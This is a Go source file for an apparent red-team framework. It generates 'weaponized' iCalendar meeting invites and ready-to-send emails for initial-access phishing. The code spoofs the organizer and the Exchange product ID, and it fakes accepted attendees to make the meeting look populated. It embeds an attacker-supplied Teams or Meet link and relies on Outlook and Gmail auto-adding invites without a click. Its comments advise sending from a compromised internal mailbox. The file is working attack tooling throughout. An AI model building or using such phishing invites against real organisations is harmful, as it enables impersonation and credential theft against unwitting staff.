// Package icalweapon builds weaponized iCalendar (.ics) meeting invites in pure
// Go — a controller-side Initial Access primitive that abuses the automatic
// calendar processing in Microsoft Outlook / Exchange and Gmail / Google
// Workspace.
//
// Many mail clients auto-add an incoming meeting REQUEST (METHOD:REQUEST) to the
// recipient's calendar BEFORE the user interacts with the message — Outlook's
// "Automatically process meeting requests" and Gmail's "Add invitations to my
// calendar" are on by default in a lot of orgs. A spoofed ORGANIZER, a
// convincing SUMMARY/DESCRIPTION and an attacker-controlled meeting URL
// (Teams / Google Meet) therefore let an operator plant a trusted-looking entry
// — with a clickable link and a reminder VALARM that fires on the victim's own
// device — without a single click. It is phishing-for-trust, not an exploit: the
// auto-add is a feature, and whether it triggers depends on the victim client's
// configuration (see RestGaps).
//
// This is the pure generator: it emits the .ics body and (optionally) a complete
// RFC822 message carrying it as a text/calendar; method=REQUEST MIME part, ready
// for the operator to inspect or hand to the `spearphish` path (SMTP via the
// target's own relay). It performs NO delivery and NO network I/O — consistent
// with the no-egress contract of the Initial Access card.
//
// stdlib-only; mirrors the honesty surface (Techniques/RestGaps) of the sibling
// weaponizers (pkg/xlsxweapon, pkg/webweapon).
package icalweapon

import (
	"crypto/rand"
	"encoding/base64"
	"errors"
	"fmt"
	"mime"
	"mime/multipart"
	"net/mail"
	"net/textproto"
	"strings"
	"time"
)

// Provider selects the online-meeting block embedded in the event.
type Provider string

const (
	ProviderNone  Provider = ""      // no online-meeting block
	ProviderTeams Provider = "teams" // X-MICROSOFT-SKYPETEAMSMEETINGURL
	ProviderGMeet Provider = "gmeet" // X-GOOGLE-CONFERENCE
)

// Attendee is one additional invitee beyond the primary target.
type Attendee struct {
	CN    string `json:"cn"`
	Email string `json:"email"`
}

// Options configures a weaponized invite.
type Options struct {
	// Spoofed organizer — what the victim sees as the meeting sender/owner.
	OrganizerCN    string
	OrganizerEmail string

	// Primary target (the victim).
	TargetCN    string
	TargetEmail string

	// Additional invitees (shown ACCEPTED to make the room look populated).
	ExtraAttendees []Attendee

	Summary     string // meeting title
	Description string // body text

	// Local wall-clock start/end as "YYYYMMDDTHHMMSS" plus an IANA zone
	// (e.g. "Europe/Berlin"); an empty TZID falls back to UTC.
	StartLocal string
	EndLocal   string
	TZID       string

	Location string

	Priority int // 1 high · 2 normal (default) · 3 low

	Provider   Provider // online-meeting block
	MeetingURL string   // operator-supplied join URL (Teams / Meet)

	DisableForwarding bool // X-MICROSOFT-DONOTFORWARDMEETING
	AllowResponses    bool // false → X-MICROSOFT-ISRESPONSEREQUESTED:FALSE
	Private           bool // CLASS:PRIVATE
	Categories        []string

	IsCancel bool // METHOD:CANCEL (retract a previously planted event)
	Sequence int  // bump to update an already-planted event

	UID    string // auto-generated hex if empty
	ProdID string // default spoofs Exchange (helps Outlook auto-processing)
	Method string // override METHOD (default REQUEST, or CANCEL when IsCancel)
}

// Techniques lists the MITRE ATT&CK techniques the invite can exercise. It is
// read by the Initial Access card and mirrors baseMap["icalweapon"] in pkg/attack.
func Techniques() []string {
	return []string{"T1566.001", "T1566.002", "T1534", "T1598.002"}
}

// RestGaps honestly states the limits of the technique.
func RestGaps() []string {
	return []string{
		"Auto-add is a VICTIM-CLIENT FEATURE, not an exploit. It depends on configuration: Outlook/Exchange 'Automatically process meeting requests', Gmail 'Add invitations to my calendar: Always / When I respond'. Hardened tenants (M365 with auto-processing off, or that only auto-add from internal senders) will NOT silently add the event.",
		"Delivery is a SEPARATE step. This builder only produces the .ics / .eml; sending it (ideally from a compromised internal mailbox via the target's own relay — the `spearphish` path) is up to the operator. Internal/trusted senders bypass most external-sender banners and raise the auto-add odds.",
		"The meeting URL (Teams / Google Meet) is OPERATOR-SUPPLIED — this tool does NOT mint a real tenant meeting; a fake join URL may be flagged, and real conferencing links require the operator to stand one up.",
		"ORGANIZER spoofing is a plaintext iCalendar field — DMARC/DKIM on the delivering message, and client 'on behalf of' rendering, can expose a mismatch between the SMTP sender and the spoofed organizer.",
		"No line folding is applied (RFC 5545 §3.1 permits long lines; most clients accept them, but a strict parser may reject >75-octet lines).",
		"The VALARM reminder fires client-side only if the event is actually added and reminders are enabled for the calendar.",
	}
}

// Generate builds the .ics body.
func (o Options) Generate() ([]byte, error) {
	if strings.TrimSpace(o.TargetEmail) == "" {
		return nil, errors.New("no target email")
	}
	if strings.TrimSpace(o.OrganizerEmail) == "" {
		return nil, errors.New("no organizer email")
	}
	if !o.IsCancel {
		if strings.TrimSpace(o.StartLocal) == "" || strings.TrimSpace(o.EndLocal) == "" {
			return nil, errors.New("start and end time are required")
		}
	}

	method := strings.ToUpper(strings.TrimSpace(o.Method))
	if method == "" {
		if o.IsCancel {
			method = "CANCEL"
		} else {
			method = "REQUEST"
		}
	}
	prodID := firstNonEmpty(o.ProdID, "Microsoft Exchange Server 2019")
	uid := strings.TrimSpace(o.UID)
	if uid == "" {
		uid = genUID()
	}

	// Attendees: target is NEEDS-ACTION; extras shown ACCEPTED (populated room).
	var attendees strings.Builder
	attendees.WriteString(attLine(o.TargetCN, o.TargetEmail, "NEEDS-ACTION"))
	for _, a := range o.ExtraAttendees {
		if strings.TrimSpace(a.Email) == "" {
			continue
		}
		attendees.WriteString(attLine(a.CN, a.Email, "ACCEPTED"))
	}

	nowUTC := time.Now().UTC().Format("20060102T150405Z")

	tzLabel, vtz := makeVTimezone(o.TZID)

	// Online-meeting block.
	meeting := ""
	if !o.IsCancel && strings.TrimSpace(o.MeetingURL) != "" {
		switch o.Provider {
		case ProviderTeams:
			meeting = "X-MICROSOFT-ONLINEMEETINGINFORMATION:{\"OnlineMeetingChannelId\":null,\"OnlineMeetingProvider\":3}\r\n" +
				"X-MICROSOFT-SKYPETEAMSMEETINGURL:" + o.MeetingURL + "\r\n" +
				"X-MICROSOFT-LOCATIONDISPLAYNAME:Microsoft Teams Meeting\r\n" +
				"X-MICROSOFT-LOCATIONSOURCE:None\r\n" +
				"X-MICROSOFT-LOCATIONS:[{\"DisplayName\":\"Microsoft Teams Meeting\"\\,\"LocationAnnotation\":\"\"\\,\"LocationUri\":\"\"\\,\"LocationStreet\":\"\"\\,\"LocationCity\":\"\"\\,\"LocationState\":\"\"\\,\"LocationCountry\":\"\"\\,\"LocationPostalCode\":\"\"\\,\"LocationFullAddress\":\"\"}]\r\n"
		case ProviderGMeet:
			meeting = "X-GOOGLE-CONFERENCE:" + o.MeetingURL + "\r\n" +
				"CREATED:" + nowUTC + "\r\n" +
				"LAST-MODIFIED:" + nowUTC + "\r\n"
		}
	}

	locationLine := ""
	if strings.TrimSpace(o.Location) != "" {
		locationLine = "LOCATION:" + escapeText(o.Location) + "\r\n"
	}

	allowRespLine := ""
	if !o.AllowResponses {
		allowRespLine = "X-MICROSOFT-ISRESPONSEREQUESTED:FALSE\r\n"
	}

	// Priority → iCal PRIORITY + MS importance.
	icalPriority, msImportance := 5, 1
	switch o.Priority {
	case 1:
		icalPriority, msImportance = 1, 2
	case 3:
		icalPriority, msImportance = 6, 0
	}

	categoriesLine := ""
	if cats := cleanCategories(o.Categories); len(cats) > 0 {
		categoriesLine = "CATEGORIES:" + strings.Join(cats, ",") + "\r\n"
	}

	class := "PUBLIC"
	if o.Private {
		class = "PRIVATE"
	}
	fwd := "FALSE"
	if o.DisableForwarding {
		fwd = "TRUE"
	}

	var b strings.Builder
	b.WriteString("BEGIN:VCALENDAR\r\n")
	b.WriteString("METHOD:" + method + "\r\n")
	b.WriteString("PRODID:" + prodID + "\r\n")
	b.WriteString("VERSION:2.0\r\n")
	b.WriteString(vtz)
	b.WriteString("BEGIN:VEVENT\r\n")
	b.WriteString(fmt.Sprintf("ORGANIZER;CN=%q:mailto:%s\r\n", o.OrganizerCN, o.OrganizerEmail))
	b.WriteString(attendees.String())
	b.WriteString("DESCRIPTION:" + escapeText(o.Description) + "\r\n")
	b.WriteString("UID:" + uid + "\r\n")
	b.WriteString("SUMMARY:" + escapeText(o.Summary) + "\r\n")
	b.WriteString(categoriesLine)
	if !o.IsCancel {
		b.WriteString("DTSTART;TZID=" + tzLabel + ":" + o.StartLocal + "\r\n")
		b.WriteString("DTEND;TZID=" + tzLabel + ":" + o.EndLocal + "\r\n")
	}
	b.WriteString("CLASS:" + class + "\r\n")
	b.WriteString(fmt.Sprintf("PRIORITY:%d\r\n", icalPriority))
	b.WriteString("DTSTAMP:" + nowUTC + "\r\n")
	b.WriteString("TRANSP:OPAQUE\r\n")
	if o.IsCancel {
		b.WriteString("STATUS:CANCELLED\r\n")
	} else {
		b.WriteString("STATUS:CONFIRMED\r\n")
	}
	b.WriteString(fmt.Sprintf("SEQUENCE:%d\r\n", o.Sequence))
	b.WriteString(locationLine)
	b.WriteString(fmt.Sprintf("X-MICROSOFT-CDO-APPT-SEQUENCE:%d\r\n", o.Sequence))
	b.WriteString("X-MICROSOFT-CDO-BUSYSTATUS:TENTATIVE\r\n")
	b.WriteString("X-MICROSOFT-CDO-INTENDEDSTATUS:BUSY\r\n")
	b.WriteString("X-MICROSOFT-CDO-ALLDAYEVENT:FALSE\r\n")
	b.WriteString(fmt.Sprintf("X-MICROSOFT-CDO-IMPORTANCE:%d\r\n", msImportance))
	b.WriteString("X-MICROSOFT-CDO-INSTTYPE:0\r\n")
	b.WriteString("X-MICROSOFT-DONOTFORWARDMEETING:" + fwd + "\r\n")
	b.WriteString(allowRespLine)
	b.WriteString(meeting)
	if !o.IsCancel {
		b.WriteString("BEGIN:VALARM\r\n")
		b.WriteString("ACTION:DISPLAY\r\n")
		b.WriteString("DESCRIPTION:REMINDER\r\n")
		b.WriteString("TRIGGER;RELATED=START:-PT15M\r\n")
		b.WriteString("END:VALARM\r\n")
	}
	b.WriteString("END:VEVENT\r\n")
	b.WriteString("END:VCALENDAR\r\n")

	return []byte(b.String()), nil
}

// Method returns the resolved iCalendar METHOD (used for the MIME part header).
func (o Options) resolvedMethod() string {
	m := strings.ToUpper(strings.TrimSpace(o.Method))
	if m != "" {
		return m
	}
	if o.IsCancel {
		return "CANCEL"
	}
	return "REQUEST"
}

// BuildEML wraps the .ics in a complete RFC822 message as a
// text/calendar; method=… MIME alternative, optionally alongside an HTML body.
// Subject defaults to the meeting SUMMARY. The message is a self-contained
// artifact for inspection or for the operator to send (e.g. via `spearphish`);
// this function performs no network I/O.
func (o Options) BuildEML(subject, bodyHTML string) ([]byte, error) {
	ics, err := o.Generate()
	if err != nil {
		return nil, err
	}
	method := o.resolvedMethod()
	if strings.TrimSpace(subject) == "" {
		subject = firstNonEmpty(o.Summary, "Meeting invitation")
	}

	var msg strings.Builder
	msg.WriteString("From: " + formatAddr(o.OrganizerCN, o.OrganizerEmail) + "\r\n")
	msg.WriteString("To: " + formatAddr(o.TargetCN, o.TargetEmail) + "\r\n")
	msg.WriteString("Subject: " + mime.QEncoding.Encode("utf-8", subject) + "\r\n")
	msg.WriteString("MIME-Version: 1.0\r\n")

	// multipart/alternative: HTML (optional) + the calendar part. The method
	// parameter on the Content-Type of the calendar part is what signals Outlook
	// to treat it as a meeting request to auto-process.
	var buf strings.Builder
	mw := multipart.NewWriter(&buf)
	boundary := "----=_rd_ical_" + genBoundary()
	if err := mw.SetBoundary(boundary); err != nil {
		return nil, err
	}

	if strings.TrimSpace(bodyHTML) != "" {
		pw, err := mw.CreatePart(textproto.MIMEHeader{
			"Content-Type":              {"text/html; charset=\"utf-8\""},
			"Content-Transfer-Encoding": {"base64"},
		})
		if err != nil {
			return nil, err
		}
		writeB64(pw, []byte(bodyHTML))
	}

	pw, err := mw.CreatePart(textproto.MIMEHeader{
		"Content-Type":              {fmt.Sprintf("text/calendar; method=%s; charset=\"utf-8\"", method)},
		"Content-Transfer-Encoding": {"base64"},
	})
	if err != nil {
		return nil, err
	}
	writeB64(pw, ics)

	if err := mw.Close(); err != nil {
		return nil, err
	}

	msg.WriteString("Content-Type: multipart/alternative; boundary=\"" + boundary + "\"\r\n\r\n")
	msg.WriteString(buf.String())
	return []byte(msg.String()), nil
}

// ── helpers ──────────────────────────────────────────────────────────────

func attLine(cn, email, partstat string) string {
	return fmt.Sprintf("ATTENDEE;ROLE=REQ-PARTICIPANT;PARTSTAT=%s;RSVP=TRUE;CN=%q:mailto:%s\r\n",
		partstat, cn, email)
}

// escapeText applies RFC 5545 §3.3.11 TEXT escaping (\\ , ; and newlines).
func escapeText(s string) string {
	r := strings.NewReplacer(
		"\\", "\\\\",
		";", "\\;",
		",", "\\,",
		"\r\n", "\\n",
		"\n", "\\n",
		"\r", "\\n",
	)
	return r.Replace(s)
}

func cleanCategories(in []string) []string {
	out := make([]string, 0, len(in))
	for _, c := range in {
		s := strings.TrimSpace(c)
		// strip control chars
		s = strings.Map(func(r rune) rune {
			if r < 0x20 || r == 0x7f {
				return -1
			}
			return r
		}, s)
		if s != "" {
			out = append(out, s)
		}
	}
	return out
}

// makeVTimezone returns a tz label and a VTIMEZONE block for the given IANA zone,
// using the zone's current UTC offset (a single-offset approximation like the
// upstream tool — see RestGaps). An empty/unknown zone falls back to UTC.
func makeVTimezone(tzid string) (label, block string) {
	tzid = strings.TrimSpace(tzid)
	if tzid == "" {
		tzid = "UTC"
	}
	loc, err := time.LoadLocation(tzid)
	if err != nil {
		loc = time.UTC
		tzid = "UTC"
	}
	now := time.Now().In(loc)
	label = now.Format("MST")
	if label == "" {
		label = tzid
	}
	off := now.Format("-0700")
	block = "BEGIN:VTIMEZONE\r\n" +
		"TZID:" + label + "\r\n" +
		"BEGIN:STANDARD\r\n" +
		"DTSTART:16010101T020000\r\n" +
		"TZOFFSETFROM:" + off + "\r\n" +
		"TZOFFSETTO:" + off + "\r\n" +
		"RRULE:FREQ=YEARLY;BYMONTH=11;BYDAY=1SU\r\n" +
		"END:STANDARD\r\n" +
		"BEGIN:DAYLIGHT\r\n" +
		"DTSTART:16010101T020000\r\n" +
		"TZOFFSETFROM:" + off + "\r\n" +
		"TZOFFSETTO:" + off + "\r\n" +
		"RRULE:FREQ=YEARLY;BYMONTH=3;BYDAY=2SU\r\n" +
		"END:DAYLIGHT\r\n" +
		"END:VTIMEZONE\r\n"
	return label, block
}

const hexUpper = "0123456789ABCDEF"

// genUID returns a 64-char uppercase-hex UID (Exchange-style).
func genUID() string {
	buf := make([]byte, 64)
	if _, err := rand.Read(buf); err != nil {
		// extremely unlikely; fall back to a fixed-but-nonempty value
		for i := range buf {
			buf[i] = byte(i)
		}
	}
	out := make([]byte, 64)
	for i, b := range buf {
		out[i] = hexUpper[int(b)%16]
	}
	return string(out)
}

func genBoundary() string {
	buf := make([]byte, 12)
	if _, err := rand.Read(buf); err != nil {
		for i := range buf {
			buf[i] = byte(i * 7)
		}
	}
	out := make([]byte, 12)
	for i, b := range buf {
		out[i] = hexUpper[int(b)%16]
	}
	return string(out)
}

func firstNonEmpty(vs ...string) string {
	for _, v := range vs {
		if strings.TrimSpace(v) != "" {
			return v
		}
	}
	return ""
}

func formatAddr(name, email string) string {
	email = strings.TrimSpace(email)
	if strings.TrimSpace(name) == "" {
		return email
	}
	a := mail.Address{Name: name, Address: email}
	return a.String()
}

func writeB64(w interface{ Write([]byte) (int, error) }, data []byte) {
	const line = 76
	enc := base64.StdEncoding.EncodeToString(data)
	for i := 0; i < len(enc); i += line {
		end := i + line
		if end > len(enc) {
			end = len(enc)
		}
		_, _ = w.Write([]byte(enc[i:end]))
		_, _ = w.Write([]byte("\r\n"))
	}
}
